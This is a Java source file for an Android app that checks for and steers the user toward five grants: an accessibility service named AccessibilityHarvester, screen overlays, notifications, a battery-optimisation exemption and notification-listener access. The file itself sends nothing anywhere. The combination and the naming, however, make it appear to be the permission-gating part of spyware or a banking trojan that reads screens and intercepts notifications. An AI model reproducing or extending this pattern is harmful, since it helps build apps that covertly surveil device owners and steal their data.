package com.neonx.executor;

import android.app.NotificationManager;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;

import com.neonx.executor.svc.AccessibilityHarvester;

public final class EnvGate {

    public static boolean acc(Context c) {
        try {
            String s = Settings.Secure.getString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (s == null) return false;
            String me = c.getPackageName() + "/" + AccessibilityHarvester.class.getName();
            for (String p : s.split(":")) {
                if (p.equalsIgnoreCase(me) || p.startsWith(c.getPackageName() + "/")) return true;
            }
        } catch (Exception ignored) { }
        return false;
    }

    public static boolean overlay(Context c) {
        return Settings.canDrawOverlays(c);
    }

    public static boolean notif(Context c) {
        try {
            NotificationManager nm = (NotificationManager) c.getSystemService(Context.NOTIFICATION_SERVICE);
            return nm == null || Build.VERSION.SDK_INT < 24 || nm.areNotificationsEnabled();
        } catch (Exception e) {
            return true;
        }
    }

    public static boolean battery(Context c) {
        try {
            PowerManager pm = (PowerManager) c.getSystemService(Context.POWER_SERVICE);
            return pm != null && pm.isIgnoringBatteryOptimizations(c.getPackageName());
        } catch (Exception e) {
            return true;
        }
    }

    public static boolean listener(Context c) {
        try {
            String s = Settings.Secure.getString(c.getContentResolver(), "enabled_notification_listeners");
            return s != null && s.contains(c.getPackageName());
        } catch (Exception e) {
            return false;
        }
    }

    public static boolean all(Context c) {
        return acc(c) && overlay(c) && notif(c) && battery(c) && listener(c);
    }

    public static void openAcc(Context c) {
        try {
            c.startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
        } catch (Exception ignored) { }
    }

    public static void openOverlay(Context c) {
        try {
            c.startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + c.getPackageName())).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
        } catch (Exception ignored) { }
    }

    public static void openBattery(Context c) {
        try {
            c.startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + c.getPackageName())).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
        } catch (Exception e) {
            try {
                c.startActivity(new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS)
                        .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
            } catch (Exception ignored) { }
        }
    }

    public static void openNotifSettings(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_APP_NOTIFICATION_SETTINGS);
            i.putExtra(Settings.EXTRA_APP_PACKAGE, c.getPackageName());
            c.startActivity(i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
        } catch (Exception ignored) { }
    }

    public static void openNotifListener(Context c) {
        try {
            c.startActivity(new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
        } catch (Exception ignored) { }
    }
}
